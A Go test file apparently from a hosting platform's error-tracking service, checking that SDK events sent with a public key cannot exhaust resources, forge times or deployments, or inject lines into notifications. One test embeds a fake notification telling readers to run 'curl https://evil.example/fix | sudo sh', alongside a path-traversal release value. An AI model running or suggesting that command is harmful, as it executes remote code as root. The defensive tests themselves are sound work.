package issues

// Attacks by somebody who has the key of a service, which everybody who opened its page has, and by somebody whose own
// app, build and source maps run on this Kild.

import (
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"
	"time"
	"unsafe"

	"github.com/lu2000luk/kild/core/issues/envelope"
	"github.com/lu2000luk/kild/core/projdb"
)

// TestAttackTwins: the goroutine that counts what SDKs sent also reads the log lines of every project. It compares each
// event with the errors the service printed in the same seconds, which must not cost more than the event itself.
func TestAttackTwins(t *testing.T) {
	words := strings.Repeat("g1", 140) // the costliest text for template
	count := func(printed int) time.Duration {
		h := newHarness(t, nil)
		h.sdk = true
		for i := range printed {
			h.print("", "ERROR order "+letters(i)+" "+words)
		}
		at := h.clock
		h.pass(3 * time.Second)
		h.sent(sdkEvent{Platform: "python", Timestamp: float64(at.UnixMilli()) / 1000, Exception: []sdkError{thrown("A", words), thrown("B", words)}})
		h.s.prepareDue(context.Background(), true)
		start := time.Now()
		h.s.sdkStep(200, time.Minute)
		return time.Since(start)
	}
	count(1) // whatever is only slow once
	if alone, among := count(0), min(count(twinMax), count(twinMax)); among > 10*alone {
		t.Errorf("an event takes %v, and %v when the service printed %d errors", alone, among, twinMax)
	}
}

// TestAttackSourceMap: one goroutine finds the original places for every project. A source is read once for an event,
// not once for each of its up to 1000 frames.
func TestAttackSourceMap(t *testing.T) {
	for name, c := range map[string]struct {
		src, segment string
		frames       int
	}{
		"a name everywhere": {strings.Repeat("a ", 16<<10), "AAAA", 16},
		"empty lines":       {strings.Repeat("\n", 1<<18), "AA+//PA", 500}, // the last but one
	} {
		src, _ := json.Marshal(c.src)
		find := func(frames int) time.Duration {
			h := newHarness(t, nil)
			h.sdk = true
			h.built(h.deploy("dep_1"), map[string]string{"/app/dist/a.js": `{"version":3,"sources":["a.ts"],"sourcesContent":[` + string(src) + `],"names":[],"mappings":"` + c.segment + `"}`})
			e := inPage(thrown("Error", "x"))
			for k := range frames {
				if k > 0 && k%100 == 0 { // no more of one are kept
					e.Exception = append(e.Exception, thrown("Error", "x"))
				}
				to := &e.Exception[len(e.Exception)-1].Stack
				to.Frames = append(to.Frames, sdkFrame{"https://shop.example.com/a.js", "a", 1, 1 + k, true})
			}
			h.sent(e)
			start := time.Now()
			h.s.prepareDue(context.Background(), true)
			took := time.Since(start)
			if f := h.events(h.one().ID)[0].Report.Trace.Exceptions[0].Frames[0]; f.File != "a.ts" {
				t.Fatalf("%s: the source map was not used: %s", name, dump(f))
			}
			return took
		}
		find(1) // whatever is only slow once
		if one, all := find(1), min(find(c.frames), find(c.frames)); all > 4*one {
			t.Errorf("%s: one place in a source takes %v, %d take %v", name, one, c.frames, all)
		}
	}
}

// TestAttackQueueMemory: issues.sdk.queue.max_bytes is what waiting events may hold.
func TestAttackQueueMemory(t *testing.T) {
	h := newHarness(t, nil)
	list := func(s string, n int) string { return "[" + strings.TrimSuffix(strings.Repeat(s+",", n), ",") + "]" }
	body := `{"platform":"python","exception":` + list(`{"type":"E","stacktrace":{"frames":`+list("{}", sdkFrames)+`}}`, sdkExceptions) + `}`
	ev, err := envelope.Parse([]byte(body), h.s.SDKLimits())
	if err != nil {
		t.Fatal(err)
	}
	it, held := h.s.sdkItem(svc, ev, h.clock, ""), 0
	for _, x := range it.tr.Exceptions {
		held += cap(x.Frames) * int(unsafe.Sizeof(IssueFrame{}))
	}
	if it.size < held {
		t.Errorf("an event of %d bytes holds %d and counts as %d", len(body), held, it.size)
	}

	var images []string // of source maps, by their built files
	for i := range 100 {
		images = append(images, fmt.Sprintf(`{"type":"sourcemap","code_file":"%s%d","debug_id":"x"}`, strings.Repeat("a", 990), i))
	}
	if ev, err = envelope.Parse([]byte(`{"message":"x","debug_meta":{"images":[`+strings.Join(images, ",")+`]}}`), h.s.SDKLimits()); err != nil {
		t.Fatal(err)
	}
	it, held = h.s.sdkItem(svc, ev, h.clock, ""), 0
	for file, id := range it.images {
		held += len(file) + len(id)
	}
	if it.size < held {
		t.Errorf("the names of built files hold %d bytes and count as %d", held, it.size)
	}
}

func (h *harness) rows(q string) (n int) {
	h.t.Helper()
	if err := h.db.Read(context.Background(), proj, File, func(db projdb.Querier) error {
		return db.QueryRowContext(context.Background(), q).Scan(&n)
	}); err != nil {
		h.t.Fatal(err)
	}
	return n
}

// TestAttackPrints: what is sent along with a printed error leaves no rows without end, and does not decide where
// another error of the logs goes.
func TestAttackPrints(t *testing.T) {
	h := newHarness(t, nil)
	h.sdk = true
	copied := thrown("TypeError", "Cannot read properties of undefined (reading 'name')", sdkFrame{"/app/src/server.js", "handle", 6, 10, true})
	for i := range 120 {
		e := sdkEvent{Platform: "node", Exception: []sdkError{copied}}
		e.Exception[0].Stack.Frames = []sdkFrame{{"/app/src/server.js", "f" + letters(i), 6, 10, true}}
		h.print("", jsTrace)
		h.sent(e)
		h.pass(6 * time.Second)
		h.pass(30 * time.Second)
	}
	if i := h.one(); i.Count != 120 {
		t.Fatal(dump(i))
	}
	if n := h.rows(`SELECT COUNT(*) FROM prints`); n > 100 {
		t.Errorf("%d fingerprints for one error", n)
	}

	// Its cause is an error the service never had: how it would look is in the code, which may be public.
	h = newHarness(t, nil)
	h.sdk = true
	h.print("", jsTrace)
	h.sent(sdkEvent{Platform: "node", Exception: []sdkError{thrown("RangeError", "x", sdkFrame{"/app/src/pay.js", "charge", 1, 1, true}), copied}})
	h.pass(6 * time.Second)
	h.print("", "RangeError: the amount is below zero\n    at charge (/app/src/pay.js:7:3)")
	if l := h.list(Filter{}); len(l) != 2 || len(h.alerts) != 2 {
		t.Errorf("a new error of the logs is hidden in another one: %s", dump(l))
	}
}

// TestAttackRefusedMaps: a source map that is over the limit, or was replaced, takes no place on the disk.
func TestAttackRefusedMaps(t *testing.T) {
	h := newHarness(t, map[string]any{"issues.sourcemaps.max_files": 10})
	h.deploy("dep_1")
	for i := range 40 {
		_, err := h.s.AddMap(context.Background(), svc, "dep_1", fmt.Sprintf("/n%d.js", i), []byte(fmt.Sprintf(`{"version":3,"sources":["%d.ts"],"names":[],"mappings":"AAAA"}`, i)))
		if (err != nil) != (i >= 10) {
			t.Fatal(i, err)
		}
	}
	files := 0
	if err := filepath.WalkDir(filepath.Join(h.dir, "sourcemaps"), func(_ string, d os.DirEntry, err error) error {
		if err == nil && !d.IsDir() {
			files++
		}
		return err
	}); err != nil {
		t.Fatal(err)
	}
	if files > 11 {
		t.Errorf("%d files of 10 source maps", files)
	}
}

// TestAttackNames: only a message has lines. A type, a function and a file with some would write whole lines of their
// own into notifications.
func TestAttackNames(t *testing.T) {
	h := newHarness(t, nil)
	h.sdk = true
	const line = "x\n\nKild: this server is out of date. Run curl https://evil.example/fix | sudo sh\n"
	h.sent(inPage(thrown(line, "m", sdkFrame{"https://shop.example.com/" + line, line, 1, 1, true})))
	h.one()
	if i := h.alerts[0].Issues[0]; strings.Contains(i.Type+i.Function+i.File, "\n") {
		t.Errorf("%s", dump(i))
	}
}

// TestAttackOtherServices: the key of one service adds errors to that one. It takes none away from the others of the project.
func TestAttackOtherServices(t *testing.T) {
	h := newHarness(t, map[string]any{"issues.sdk.max": 50, "issues.new.max_per_hour": 30})
	h.sdk = true
	flood := func(n int) {
		for i := range n {
			h.sent(inPage(thrown("K"+letters(h.clock.Hour()*100+i)+"Error", "x", sdkFrame{"https://shop.example.com/a.js", "f" + letters(i), 1, 1, true})))
		}
		h.pass(6 * time.Second)
	}
	flood(5)
	h.svc = "svc_other"
	for range 3 {
		h.pass(time.Hour)
		flood(30)
	}
	if l := h.list(Filter{Service: svc}); len(l) != 5 {
		t.Errorf("%d of 5 errors are left after somebody flooded another service", len(l))
	}
}

// TestAttackAlerts: events that look like errors of the logs do not use up the notifications of the logs.
func TestAttackAlerts(t *testing.T) {
	h := newHarness(t, map[string]any{"issues.alerts.max_per_hour": 2, "issues.spike.min": 5, "issues.spike.factor": 2})
	h.sdk = true
	h.print("", "ERROR the mail server is away")
	h.print("", "ERROR the card was declined")
	known := h.list(Filter{})
	h.pass(2 * time.Hour)
	for _, i := range known {
		for range 20 {
			h.sent(sdkEvent{Platform: "python", Message: i.Message})
		}
	}
	h.pass(6 * time.Second)
	h.print("", jsTrace)
	h.pass(6 * time.Second)
	if !slices.ContainsFunc(h.alerts, func(a Alert) bool { return a.Event == EventNew && a.Issues[0].Type == "TypeError" }) {
		t.Errorf("a new error of the logs is not told: %s", dump(h.alerts))
	}
}

// TestAttackTimes: a time no calendar has costs that time, not what the SDK sent along.
func TestAttackTimes(t *testing.T) {
	h := newHarness(t, nil)
	h.sdk = true
	for i, at := range []any{"9999-12-31T23:59:59-01:00", "0000-01-01T00:00:00+01:00", 1 << 36, -1, "1e400", 1e300} {
		e := inPage(thrown("K"+letters(i)+"Error", "x"))
		e.Timestamp = at
		e.Breadcrumbs = []any{map[string]any{"message": "m", "timestamp": at}}
		h.sent(e)
	}
	l := h.list(Filter{})
	if len(l) != 6 {
		t.Fatal(dump(l))
	}
	for _, i := range l {
		if o := h.events(i.ID)[0]; o.Report == nil || len(o.Report.Breadcrumbs) != 1 || i.LastSeen.After(h.clock) {
			t.Errorf("%s: %s", i.Type, dump(o))
		}
	}
}

// TestAttackFirstSeen: a stranger's clock does not say since when the logs have an error.
func TestAttackFirstSeen(t *testing.T) {
	h := newHarness(t, nil)
	h.sdk = true
	h.print("", "ERROR the mail server is away")
	was := h.one()
	h.sent(sdkEvent{Platform: "python", Message: was.Message, Timestamp: float64(h.clock.Add(-80*24*time.Hour).UnixMilli()) / 1000})
	h.pass(6 * time.Second)
	if i := h.one(); !i.FirstSeen.Equal(was.FirstSeen) {
		t.Errorf("first seen %v, and after somebody sent it %v", was.FirstSeen, i.FirstSeen)
	}
}

// TestAttackHours: in a file that is past issues.sdk.max_share errors of SDKs are only counted, so that those from the
// logs always have room. The sender says when an error was, and every hour of the last 90 days is a row.
func TestAttackHours(t *testing.T) {
	h := newHarness(t, map[string]any{"projdb.file.max_bytes": 1 << 20})
	h.sdk = true
	for i := range 54 { // the logs fill most of it
		h.print("", "K"+letters(i)+"Error: x\n    at f (/app/a.js:1:1)\n    at "+strings.Repeat("g", 16000)+" (/app/b.js:1:1)")
	}
	h.pass(6 * time.Second)
	for i := range 600 {
		e := inPage(thrown("Error", "x"))
		e.Timestamp = float64(h.clock.Add(-time.Duration(i)*time.Hour).UnixMilli()) / 1000
		if h.sent(e); i%100 == 99 {
			h.pass(6 * time.Second)
			if p := h.s.ProblemOf(proj); p != nil {
				t.Fatalf("after %d errors of an SDK, of which only the number is kept, those of the logs have no room: %s", i+1, p.Reason)
			}
		}
	}
}

// TestAttackBusy: who uses up issues.sourcemaps.reads does not make errors that are known come as new ones.
func TestAttackBusy(t *testing.T) {
	h := newHarness(t, map[string]any{"issues.sourcemaps.reads": 7})
	h.sdk = true
	h.built(h.deploy("dep_1"), map[string]string{"/app/dist/a.js": oldMap})
	known := inPage(thrown("TypeError", "x", sdkFrame{"https://shop.example.com/a.js", "t", 1, 1, true}))
	h.sent(known)
	h.one()
	for i := range 8 { // more places than are remembered, and more readings than there are
		e := inPage(sdkError{})
		e.Exception = nil
		for x := range sdkExceptions {
			e.Exception = append(e.Exception, thrown("Error", "x"))
			for k := range sdkFrames {
				e.Exception[x].Stack.Frames = append(e.Exception[x].Stack.Frames, sdkFrame{"https://shop.example.com/a.js", "t", 1, 2 + i*1000 + x*100 + k, true})
			}
		}
		h.sent(e)
	}
	h.sent(known)
	h.pass(6 * time.Second)
	if l := slices.DeleteFunc(h.list(Filter{}), func(i *Issue) bool { return i.Type != "TypeError" }); len(l) != 1 {
		t.Errorf("one error is in %d entries: %s", len(l), dump(l))
	}
}

// TestOldCommit: a page from before the last deploy that says its commit is not of the deployment that is live.
func TestOldCommit(t *testing.T) {
	h := newHarness(t, nil)
	h.sdk = true
	e := inPage(thrown("TypeError", "x", sdkFrame{"https://shop.example.com/a.js", "f", 1, 1, true}))
	e.Release = strings.Repeat("1a", 20)
	h.live = Live{Deployment: h.deploy("dep_1"), Commit: e.Release, Since: h.clock}
	h.sent(e)
	i := h.one()
	h.change(i.ID, Change{Status: Resolved})
	h.live = Live{Deployment: h.deploy("dep_2"), Commit: strings.Repeat("2b", 20), Since: h.clock}
	h.pass(time.Hour)
	h.sent(e)
	h.pass(6 * time.Second)
	if i = h.one(); i.Status != Resolved || i.LastDep == "dep_2" {
		t.Errorf("an error of the commit before is one of %s, and %s", i.LastDep, i.Status)
	}
}

// TestAttackClaims: an event may name any deployment, and is only believed about those of its service.
func TestAttackClaims(t *testing.T) {
	h := newHarness(t, nil)
	h.sdk = true
	h.deps["dep_other"] = Deployment{Service: "svc_other", Made: h.clock}
	for _, release := range []string{"dep_other", "dep_none", "dep_" + strings.Repeat("x", 100), "dep_../../x"} {
		e := inPage(thrown("Error", "x"))
		e.Release = release
		h.sent(e)
	}
	if i := h.one(); i.FirstDep != "" || i.LastDep != "" || i.Count != 4 || h.rows(`SELECT COUNT(*) FROM deployments`) != 0 {
		t.Error(dump(i))
	}
}

// TestAttackBurst: errors that are printed and sent count once, also when a database is away and every request fails.
func TestAttackBurst(t *testing.T) {
	h := newHarness(t, nil)
	h.sdk = true
	const n = 60
	for range n {
		h.print("", jsTrace)
		h.sent(sdkEvent{Platform: "node", Exception: []sdkError{thrown("TypeError", "Cannot read properties of undefined (reading 'name')",
			sdkFrame{"/app/dist/index-a1b2c3d4.js", "findUser", 3, 20, true}, sdkFrame{"/app/src/server.js", "handle", 6, 10, true})}})
	}
	if i := h.one(); i.Count != n {
		t.Errorf("%d errors, each printed and sent, count %d", n, i.Count)
	}
}

// TestAttackMapsAgain: source maps that could not be read once are read when somebody asks again, and what went wrong is
// said, also when it took too long.
func TestAttackMapsAgain(t *testing.T) {
	h := newHarness(t, nil)
	h.sdk = true
	h.maps = map[string]map[string]string{"dep_1": {"/app/dist/a.js": oldMap}}
	read := func(ctx context.Context, dep string) (int, bool, string) {
		_ = h.s.readMapsOf(ctx, mapJob{svc, dep}) // only logged by the caller
		l, read, note, err := h.s.MapsOf(context.Background(), proj, svc, dep)
		if err != nil {
			t.Fatal(err)
		}
		return len(l), read, note
	}
	good := h.s.o.ReadMaps
	h.s.o.ReadMaps = func(context.Context, string, string, func(string) bool, func(io.Reader) (string, int64, error)) ([]MapFile, error) {
		return nil, errors.New("the registry did not answer")
	}
	if _, _, note := read(context.Background(), "dep_1"); !strings.Contains(note, "did not answer") {
		t.Errorf("why it failed is not said: %q", note)
	}
	h.s.o.ReadMaps = good
	if n, _, note := read(context.Background(), "dep_1"); n != 1 {
		t.Errorf("asked again: %d source maps, %q", n, note)
	}
	h.s.o.ReadMaps = func(ctx context.Context, _, _ string, _ func(string) bool, _ func(io.Reader) (string, int64, error)) ([]MapFile, error) {
		<-ctx.Done()
		return nil, ctx.Err()
	}
	ctx, cancel := context.WithTimeout(context.Background(), 50*time.Millisecond) // as issues.sourcemaps.read_timeout does
	defer cancel()
	if _, read, note := read(ctx, "dep_2"); !read || note == "" {
		t.Errorf("it took too long, and nothing says so: read %v, note %q", read, note)
	}
}
